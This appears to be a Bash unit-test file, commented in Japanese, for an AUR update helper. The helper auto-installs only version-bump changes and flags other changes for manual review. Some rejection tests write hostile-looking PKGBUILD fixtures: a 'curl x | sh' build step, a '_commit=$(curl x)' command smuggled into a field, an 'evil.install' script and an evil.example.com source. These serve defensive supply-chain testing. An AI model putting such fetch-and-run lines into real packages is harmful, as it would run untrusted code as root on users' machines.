#!/usr/bin/env bash

# bin/update-aur のユニットテスト (yay・curl を fake に差し替え、NW 不要)。
#
# 担保したいのは:
#   * 前回適用時に記録したメンテナと今のメンテナが同じで、PKGBUILD/.SRCINFO の差分がバージョン更新だけなら自動で更新する。
#     取得元 URL は、数字とコミットハッシュを除いて前回と同じとき (ホスト・パスが同じ) だけバージョン更新とみなす。
#   * それ以外 (記録なし・メンテナ変更・orphan・install スクリプト追加・取得元ドメイン変更・
#     depends 追加・他ファイル変更) は自動更新せず、手動確認に回し、update-aur --report を案内する。
#   * 自動で更新できる差分でも、AUR 側の最終更新から UPDATE_AUR_MIN_AGE_DAYS 日 (既定 3) 経つまでは更新せず、wait: に出す。
#     --apply で名指ししたパッケージは、経過日数に関係なく入れる。
#   * --report は手動確認に回った件の判定材料と差分を出すだけで、yay -S しない。
#   * --apply は yay -S が成功したときだけ、今のメンテナを記録する。
#   * --local は、ダウンロード先にある、入っている版より新しい配布ファイルを AUR の PKGBUILD の source と同じ名前の形で探し、
#     ビルドキャッシュの PKGBUILD の写しを pkgver だけ上げて、そのファイルで makepkg -i する。
#     ビルドキャッシュは書き換えない。名前の形が違うファイルと、新しくないファイルは使わない。

script_dir=$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd) && readonly script_dir
bin_dir=$(cd "${script_dir}/.." && pwd) && readonly bin_dir

check() {
  local desc="$1" expected="$2" actual="$3"
  if [[ ${expected} != "${actual}" ]]; then
    fail=$((fail + 1))
    printf 'FAIL - %s\n  expected: %q\n  actual:   %q\n' "${desc}" "${expected}" "${actual}"
    return
  fi
  pass=$((pass + 1))
  printf 'ok   - %s\n' "${desc}"
}

contains() { grep -qF -- "$2" <<<"$1" && echo 1 || echo 0; }

# yay: -Qua で FAKE_PKG の更新を 1 件出し、-S は引数を記録する。
# curl: AUR RPC の応答として FAKE_PKG と FAKE_MAINTAINER を返す。最終更新は FAKE_LAST_MODIFIED (既定は十分に古い)。
write_fake_bins() {
  fakebin="${tmproot}/bin"
  mkdir -p "${fakebin}"
  cat >"${fakebin}/yay" <<'FAKE'
#!/usr/bin/env bash
[[ $1 == -Qua ]] && echo "$FAKE_PKG 1.0-1 -> 2.0-1" && exit 0
echo "$*" >>"$FAKE_YAY_LOG"
[[ -z $FAKE_YAY_FAIL ]]
FAKE
  cat >"${fakebin}/curl" <<'FAKE'
#!/usr/bin/env bash
printf '{"results":[{"Name":"%s","PackageBase":"%s","Maintainer":"%s","NumVotes":1,"LastModified":%s}]}\n' "$FAKE_PKG" "$FAKE_PKG" "$FAKE_MAINTAINER" "${FAKE_LAST_MODIFIED:-0}"
FAKE
  cat >"${fakebin}/pacman" <<'FAKE'
#!/usr/bin/env bash
[[ $1 == -Q && -n $FAKE_INSTALLED ]] && echo "$2 $FAKE_INSTALLED"
FAKE
  cat >"${fakebin}/makepkg" <<'FAKE'
#!/usr/bin/env bash
{
  echo "args: $*"
  grep -E '^(pkgver|pkgrel)=' PKGBUILD
  ls
} >>"$FAKE_MAKEPKG_LOG"
FAKE
  cat >"${fakebin}/fzf" <<'FAKE'
#!/usr/bin/env bash
head -1
FAKE
  chmod +x "${fakebin}/yay" "${fakebin}/curl" "${fakebin}/pacman" "${fakebin}/makepkg" "${fakebin}/fzf"
}

git_q() { git -c user.name=t -c user.email=t@t -c init.defaultBranch=master "$@" >/dev/null 2>&1; }

pkgbuild() {
  cat <<EOF
pkgname=google-chrome
pkgver=$1
pkgrel=1
source_x86_64=("https://dl.google.com/linux/google-chrome-stable_\${pkgver}-1_amd64.deb")
sha512sums_x86_64=('$2')
EOF
}

srcinfo() {
  printf 'pkgbase = google-chrome\n\tpkgver = %s\n\tpkgrel = 1\n\tsource_x86_64 = https://%s/google-chrome-stable_%s-1_amd64.deb\n\tsha512sums_x86_64 = %s\n\npkgname = google-chrome\n' \
    "$1" "${3:-dl.google.com/linux}" "$1" "$2"
}

# AUR 側 (origin) に 1.0 を置き、yay のキャッシュとして clone する。
# キャッシュには前回適用時のメンテナとして ${recorded} を記録する (空なら記録しない)。
# その後 origin へ 2.0 の更新を積む。$1 は 2.0、$2 は 1.0 の commit 前に origin で実行する追加の変更。
setup_repo() {
  local extra=$1 base_extra=${2:-:} origin="${tmproot}/origin" cache="${tmproot}/cache/google-chrome"
  rm -rf "${origin}" "${tmproot}/cache"
  mkdir -p "${origin}"
  git_q init "${origin}"
  pkgbuild 1.0 aaaa >"${origin}/PKGBUILD"
  srcinfo 1.0 aaaa >"${origin}/.SRCINFO"
  (cd "${origin}" && eval "${base_extra}")
  git_q -C "${origin}" add -A
  git_q -C "${origin}" commit -m 1.0
  git_q clone "${origin}" "${cache}"
  [[ -n ${recorded} ]] && git -C "${cache}" config update-aur.maintainer "${recorded}"
  pkgbuild 2.0 bbbb >"${origin}/PKGBUILD"
  srcinfo 2.0 bbbb >"${origin}/.SRCINFO"
  (cd "${origin}" && eval "${extra}")
  git_q -C "${origin}" add -A
  git_q -C "${origin}" commit -m 2.0
}

# update-aur を実行し (引数の既定は -e)、出力を ${out}、yay -S の引数を ${yay_log} へ。
run() {
  local pkg=$1 maintainer=$2
  shift 2
  [[ $# -eq 0 ]] && set -- -e
  local log="${tmproot}/yay.log"
  : >"${log}"
  out=$(
    PATH="${fakebin}:${bin_dir}:/usr/bin" FAKE_PKG="${pkg}" FAKE_MAINTAINER="${maintainer}" \
      FAKE_YAY_LOG="${log}" UPDATE_AUR_CACHE="${tmproot}/cache" "${bin_dir}/update-aur" "$@" 2>&1
  )
  yay_log=$(cat "${log}")
}

recorded_maintainer() { git -C "${tmproot}/cache/google-chrome" config --get update-aur.maintainer; }

test_version_bump_is_updated() {
  setup_repo ":"
  run google-chrome gromit
  check "バージョン更新だけなら手動確認に出さない" 0 "$(contains "${out}" "manual:")"
  check "バージョン更新だけなら yay -S する" 1 "$(contains "${yay_log}" "-S --noconfirm --answerdiff None --answerclean None google-chrome")"
}

test_commit_bump_is_updated() {
  setup_repo "echo _commit=2222222def >>PKGBUILD; srcinfo 2.0 bbbb dl.google.com/2222222def >.SRCINFO" \
    "echo _commit=1111111abc >>PKGBUILD; srcinfo 1.0 aaaa dl.google.com/1111111abc >.SRCINFO"
  run google-chrome gromit
  check "コミットハッシュの更新だけなら手動確認に出さない" 0 "$(contains "${out}" "manual:")"
  check "コミットハッシュの更新だけなら yay -S する" 1 "$(contains "${yay_log}" "google-chrome")"
}

test_provides_bump_is_updated() {
  setup_repo "printf '\tprovides = chrome=2.0\n' >>.SRCINFO" "printf '\tprovides = chrome=1.0\n' >>.SRCINFO"
  run google-chrome gromit
  check "provides の版だけの更新なら手動確認に出さない" 0 "$(contains "${out}" "manual:")"
  check "provides の版だけの更新なら yay -S する" 1 "$(contains "${yay_log}" "google-chrome")"
}

test_multiple_sums_on_one_line_is_updated() {
  setup_repo "echo \"sha256sums_aarch64=('bbbb' 'dddd')\" >>PKGBUILD" "echo \"sha256sums_aarch64=('aaaa' 'cccc')\" >>PKGBUILD"
  run google-chrome gromit
  check "1 行に並んだチェックサムの更新だけなら手動確認に出さない" 0 "$(contains "${out}" "manual:")"
  check "1 行に並んだチェックサムの更新だけなら yay -S する" 1 "$(contains "${yay_log}" "google-chrome")"
}

test_announces_itself() {
  setup_repo ":"
  run google-chrome gromit
  check "AUR の確認を始めたことを出す" 1 "$(contains "${out}" "Checking AUR updates")"
}

test_no_build_cache() {
  setup_repo ":"
  rm -rf "${tmproot}/cache"
  run google-chrome gromit
  check "ビルドキャッシュなし: 手動確認に出す" 1 "$(contains "${out}" "manual: google-chrome (no build cache")"
  check "ビルドキャッシュなし: git のエラーを出さない" 0 "$(contains "${out}" "fatal:")"
}

seconds_ago() { echo $(($(date +%s) - $1)); }

test_recent_update_waits() {
  setup_repo ":"
  FAKE_LAST_MODIFIED=$(seconds_ago $((3 * 86400 - 60))) run google-chrome gromit
  check "最終更新から 3 日未満: yay -S しない" "" "${yay_log}"
  check "最終更新から 3 日未満: wait に出す" 1 "$(contains "${out}" "wait: google-chrome (updated 2d ago")"
  check "最終更新から 3 日未満: 手動確認に出さない" 0 "$(contains "${out}" "manual:")"
}

test_aged_update_is_updated() {
  setup_repo ":"
  FAKE_LAST_MODIFIED=$(seconds_ago $((3 * 86400))) run google-chrome gromit
  check "最終更新からちょうど 3 日: yay -S する" 1 "$(contains "${yay_log}" "google-chrome")"
}

test_min_age_is_configurable() {
  setup_repo ":"
  FAKE_LAST_MODIFIED=$(seconds_ago 0) UPDATE_AUR_MIN_AGE_DAYS=0 run google-chrome gromit
  check "待機 0 日の設定: 更新直後でも yay -S する" 1 "$(contains "${yay_log}" "google-chrome")"
}

test_recent_manual_stays_manual() {
  setup_repo "echo 'install=evil.install' >>PKGBUILD"
  FAKE_LAST_MODIFIED=$(seconds_ago 0) run google-chrome gromit
  check "更新直後でも手動確認の件は manual に出す" 1 "$(contains "${out}" "manual: google-chrome")"
  check "更新直後でも手動確認の件は wait に出さない" 0 "$(contains "${out}" "wait:")"
}

test_report_lists_waiting() {
  setup_repo ":"
  FAKE_LAST_MODIFIED=$(seconds_ago 0) run google-chrome gromit --report
  check "--report: 待ち中の件を wait に出す" 1 "$(contains "${out}" "wait: google-chrome")"
  check "--report: 待ち中の件を auto に出さない" 0 "$(contains "${out}" "auto (")"
}

test_apply_ignores_min_age() {
  setup_repo ":"
  FAKE_LAST_MODIFIED=$(seconds_ago 0) run google-chrome gromit --apply google-chrome
  check "--apply: 更新直後でも yay -S する" 1 "$(contains "${yay_log}" "google-chrome")"
}

test_rejected() {
  local desc=$1 extra=$2 pkg=${3:-google-chrome} maintainer=${4:-gromit} base_extra=${5:-:} recorded=${6-gromit}
  setup_repo "${extra}" "${base_extra}"
  run "${pkg}" "${maintainer}"
  check "${desc}: yay -S しない" "" "${yay_log}"
  check "${desc}: 手動確認に出す" 1 "$(contains "${out}" "manual: ${pkg}")"
  check "${desc}: 判定材料を出すコマンドを案内する" 1 "$(contains "${out}" "update-aur --report")"
}

test_report() {
  setup_repo "echo 'install=evil.install' >>PKGBUILD"
  run google-chrome gromit --report
  check "--report: yay -S しない" "" "${yay_log}"
  check "--report: パッケージの見出しを出す" 1 "$(contains "${out}" "=== google-chrome")"
  check "--report: 注意点を出す" 1 "$(contains "${out}" "! install script (runs as root)")"
  check "--report: 差分本体を出す" 1 "$(contains "${out}" "+install=evil.install")"
}

test_apply_records_maintainer() {
  local recorded=
  setup_repo ":"
  run google-chrome gromit --apply google-chrome
  check "--apply: yay -S する" 1 "$(contains "${yay_log}" "-S --noconfirm --answerdiff None --answerclean None google-chrome")"
  check "--apply: 成功したらメンテナを記録する" gromit "$(recorded_maintainer)"
}

test_apply_failure_does_not_record() {
  local recorded=
  setup_repo ":"
  FAKE_YAY_FAIL=1 run google-chrome gromit --apply google-chrome
  check "--apply: yay -S が失敗したら記録しない" "" "$(recorded_maintainer)"
}

# yay のキャッシュに foo-bin 1.0 を置く。source は版を含む .deb と、版を含まない補助ファイル。
# ダウンロード先は空にして作り直す。
setup_local() {
  local cache="${tmproot}/cache/foo-bin"
  downloads="${tmproot}/downloads"
  rm -rf "${tmproot}/cache" "${downloads}"
  mkdir -p "${cache}" "${downloads}"
  git_q init "${cache}"
  printf 'pkgname=foo-bin\npkgver=1.0\npkgrel=3\n_commit=1111111abc\n' >"${cache}/PKGBUILD"
  printf 'pkgbase = foo-bin\n\tpkgver = 1.0\n\tpkgrel = 3\n\tsource = foo_1.0_amd64.deb::https://dl.example.com/1111111abc/foo_1.0_amd64.deb\n\tsource = foo.sh\n\npkgname = foo-bin\n' >"${cache}/.SRCINFO"
  echo launcher >"${cache}/foo.sh"
  git_q -C "${cache}" add -A
  git_q -C "${cache}" commit -m 1.0
}

# update-aur --local を実行し、出力を ${out}、終了コードを ${status}、fake の makepkg が見た物を ${makepkg_log} へ。
run_local() {
  local log="${tmproot}/makepkg.log"
  : >"${log}"
  status=0
  out=$(
    PATH="${fakebin}:${bin_dir}:/usr/bin" FAKE_INSTALLED="${installed-1.0-3}" FAKE_MAKEPKG_LOG="${log}" \
      UPDATE_AUR_CACHE="${tmproot}/cache" UPDATE_AUR_DOWNLOADS="${downloads}" "${bin_dir}/update-aur" --local 2>&1
  ) || status=$?
  makepkg_log=$(cat "${log}")
}

test_local_builds_from_downloaded_file() {
  setup_local
  echo new >"${downloads}/foo_2.0_amd64.deb"
  run_local
  check "--local: 成功する" 0 "${status}"
  check "--local: チェックサムを照らさずにビルドして入れる" 1 "$(contains "${makepkg_log}" "args: -fi --skipchecksums")"
  check "--local: pkgver をファイル名の版にする" 1 "$(contains "${makepkg_log}" "pkgver=2.0")"
  check "--local: pkgrel を 1 に戻す" 1 "$(contains "${makepkg_log}" "pkgrel=1")"
  check "--local: 落としたファイルを source の名前で置く" 1 "$(contains "${makepkg_log}" "foo_2.0_amd64.deb")"
  check "--local: 版を含まない source も写す" 1 "$(contains "${makepkg_log}" "foo.sh")"
  check "--local: 使うファイルを出す" 1 "$(contains "${out}" "${downloads}/foo_2.0_amd64.deb")"
  check "--local: 使うファイルの sha256 を出す" 1 "$(contains "${out}" "$(sha256sum "${downloads}/foo_2.0_amd64.deb" | cut -d' ' -f1)")"
  check "--local: ビルドキャッシュの PKGBUILD を書き換えない" "" "$(git -C "${tmproot}/cache/foo-bin" status --porcelain)"
}

test_local_rejected() {
  local desc=$1 file=$2 installed=${3-1.0-3}
  setup_local
  echo x >"${downloads}/${file}"
  run_local
  check "--local: ${desc}: makepkg しない" "" "${makepkg_log}"
  check "--local: ${desc}: 失敗で終わる" 1 "${status}"
  check "--local: ${desc}: 探した場所を出す" 1 "$(contains "${out}" "${downloads}")"
}

test_local_picks_one_of_many() {
  setup_local
  echo a >"${downloads}/foo_2.0_amd64.deb"
  echo b >"${downloads}/foo_10.0_amd64.deb"
  run_local
  check "--local: 候補が複数なら新しい版を先頭にして選ばせる" 1 "$(contains "${makepkg_log}" "pkgver=10.0")"
  check "--local: 選ばなかった候補は使わない" 0 "$(contains "${makepkg_log}" "pkgver=2.0")"
}

main() {
  tmproot=$(mktemp -d)
  trap 'rm -rf "${tmproot}"' EXIT
  pass=0
  fail=0
  recorded=gromit
  write_fake_bins

  test_version_bump_is_updated
  test_commit_bump_is_updated
  test_provides_bump_is_updated
  test_multiple_sums_on_one_line_is_updated
  test_announces_itself
  test_no_build_cache
  test_recent_update_waits
  test_aged_update_is_updated
  test_min_age_is_configurable
  test_recent_manual_stays_manual
  test_report_lists_waiting
  test_apply_ignores_min_age
  test_rejected "メンテナの記録なし" ":" google-chrome gromit "" ""
  test_rejected "メンテナ変更" ":" google-chrome attacker
  test_rejected "orphan" ":" google-chrome - ":" -
  test_rejected "install スクリプト追加" "echo 'install=evil.install' >>PKGBUILD"
  test_rejected "build 手順の変更" "echo 'package() { curl x | sh; }' >>PKGBUILD"
  test_rejected "取得元ドメイン変更" "srcinfo 2.0 bbbb evil.example.com >.SRCINFO"
  test_rejected "同じホストで取得元パス変更" "srcinfo 2.0 bbbb dl.google.com/evil >.SRCINFO"
  test_rejected "depends 追加" "printf '\tdepends = evil-bin\n' >>.SRCINFO"
  test_rejected "provides の名前変更" "printf '\tprovides = evil=2.0\n' >>.SRCINFO" google-chrome gromit "printf '\tprovides = chrome=1.0\n' >>.SRCINFO"
  test_rejected "他ファイル変更" "echo x >evil.sh"
  test_rejected "_commit をハッシュ以外へ変更" "echo '_commit=\$(curl x)' >>PKGBUILD" google-chrome gromit "echo _commit=1111111abc >>PKGBUILD"
  test_report
  test_apply_records_maintainer
  test_apply_failure_does_not_record
  test_local_builds_from_downloaded_file
  test_local_rejected "入っている版と同じ" foo_1.0_amd64.deb
  test_local_rejected "入っている版より古い" foo_1.0_amd64.deb 3.0-1
  test_local_rejected "source と名前の形が違う" foo-2.0.x86_64.rpm
  test_local_rejected "版が版番号の形でない" "foo_2.0;x_amd64.deb"
  test_local_rejected "入っていないパッケージ" foo_2.0_amd64.deb ""
  test_local_picks_one_of_many

  printf '\n%d passed, %d failed\n' "${pass}" "${fail}"
  [[ ${fail} -eq 0 ]]
}
main "$@"
